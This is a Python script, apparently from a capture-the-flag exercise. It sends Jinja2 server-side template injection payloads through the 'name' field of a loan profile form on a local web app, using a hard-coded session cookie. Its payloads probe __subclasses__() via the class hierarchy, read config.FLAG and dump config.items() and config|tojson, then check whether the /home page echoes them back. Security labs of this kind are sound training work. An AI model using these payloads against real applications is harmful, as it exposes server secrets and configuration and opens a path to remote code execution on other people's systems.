import requests

TARGET = "http://127.0.0.1:32789"
PROFILE_URL = TARGET + "/profile"
HOME_URL = TARGET + "/home"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

def submit(name_payload):
    data = BASE_DATA.copy()
    data["name"] = name_payload
    try:
        r = requests.post(PROFILE_URL, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code, len(r.text), r.headers.get('Location', '')
    except Exception as e:
        return None, None, str(e)

print("[*] Re-checking /profile name field AST parsing signal...")
tests = [
    ("baseline_normal", "John"),
    ("ssti_calc", "{{7*7}}"),
    ("trigger_subclasses", "{{''.__class__.__mro__[1].__subclasses__()}}"),
    ("if_true_trigger", "{% if 1==1 %}{{''.__class__.__mro__[1].__subclasses__()}}{% endif %}"),
    ("if_false_trigger", "{% if 1==2 %}{{''.__class__.__mro__[1].__subclasses__()}}{% endif %}"),
    ("config_flag_access", "{{config.FLAG}}"),
    ("config_flag_slice", "{{config.FLAG[0]}}"),
    ("config_flag_len", "{{config.FLAG|length}}"),
    ("config_keys", "{{config.keys()}}"),
    ("config_items", "{{config.items()}}"),
    ("request_class", "{{request.__class__}}"),
    ("self_class", "{{self.__class__}}"),
    ("lipsum", "{{lipsum}}"),
    ("cycler", "{{cycler}}"),
    ("joiner", "{{joiner}}"),
    ("namespace", "{{namespace}}"),
    ("undefined_var", "{{undefined_xyz}}"),
    ("syntax_error", "{{7*}}"),
    ("block_error", "{% if %}"),
]

print(f"{'Name':<25} {'Status':<8} {'Len':<8} {'Location'}")
print("-" * 70)
for name, payload in tests:
    status, length, loc = submit(payload)
    print(f"{name:<25} {str(status):<8} {str(length):<8} {loc}")

# Also check what gets stored on /home for key payloads
print("\n[*] Checking /home echo for key payloads...")
def submit_and_check_home(name_payload):
    data = BASE_DATA.copy()
    data["name"] = name_payload
    r1 = requests.post(PROFILE_URL, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
    if r1.status_code == 302:
        r2 = requests.get(HOME_URL, cookies=COOKIE, timeout=10)
        import re
        m = re.search(r'Welcome\s+(.+?)\s+Doe', r2.text)
        echoed = m.group(1) if m else "NO_MATCH"
        return r1.status_code, echoed
    return r1.status_code, r1.text[:100]

home_tests = [
    ("baseline", "John"),
    ("config_flag", "{{config.FLAG}}"),
    ("config_flag_str", "{{config.FLAG|string}}"),
    ("config_flag_repr", "{{config.FLAG|repr}}"),
    ("config_tojson", "{{config|tojson}}"),
    ("config_flag_tojson", "{{config.FLAG|tojson}}"),
]

for name, payload in home_tests:
    status, echoed = submit_and_check_home(payload)
    print(f"  {name:<20} -> status={status}, home_echo='{echoed[:80]}'")

print("\n[*] Done.")
